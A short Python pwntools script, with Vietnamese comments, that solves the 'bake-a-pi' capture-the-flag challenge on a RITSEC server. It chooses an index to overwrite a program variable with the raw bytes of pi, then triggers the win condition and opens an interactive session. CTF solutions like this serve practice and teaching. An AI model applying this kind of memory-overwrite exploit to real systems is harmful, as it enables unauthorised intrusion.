from pwn import *

# Thiết lập log để bạn thấy rõ quá trình gửi
# context.log_level = 'debug'

def solve():
    # Chạy process local
    # p = process('./pi.bin')
    p = remote('bake-a-pi.ctf.ritsec.club', 1555)

    # 1. Chờ đến khi thấy hàng gạch ngang (vì hàng này có \n nên chắc chắn nhận được)
    p.recvuntil(b'------------------------------------------------------------\n')

    # 2. Gửi lệnh chọn 'C' (Change ingredient)
    # Chúng ta gửi luôn, không đợi menu hiện ra
    p.sendline(b'C')

    # 3. Gửi index 8 để ghi đè vào biến pi
    # Thêm một chút thời gian chờ cực ngắn để tránh nghẽn pipe
    sleep(0.1) 
    p.sendline(b'8')

    # 4. Gửi giá trị Pi lấy từ objdump của bạn
    # 18 2d 44 54 fb 21 09 40
    pi_payload = b"\x18\x2d\x44\x54\xfb\x21\x09\x40"
    sleep(0.1)
    p.sendline(pi_payload)

    # 5. Cuối cùng gửi 'T' để thực hiện Taste test
    sleep(0.1)
    p.sendline(b'T')

    p.interactive()

if __name__ == "__main__":
    solve()